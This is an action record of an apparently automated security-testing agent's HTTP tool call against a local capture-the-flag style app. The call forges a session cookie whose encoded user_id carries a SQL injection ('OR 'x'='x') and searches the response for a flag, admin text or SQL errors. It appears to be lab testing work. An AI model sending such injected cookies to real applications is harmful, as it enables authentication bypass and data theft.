# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比响应体是否包含非John Doe用户名或flag片段","directly_call_identifier":"sqli_dashboard_wildcard_check","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoiMTAwMzInIE9SICd4Jz0neCJ9.ahjung.-kJjP1zLWXV95Sg724WxFxzeuqc","keyword":"flag","method":"GET","redirect-times":0,"regexp-match":"(flag\\{|Welcome|admin|root|error|SQL)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/dashboard"},"next_movements":[{"id":"sqli_session_secondary_injection","op":"doing"}]}
```

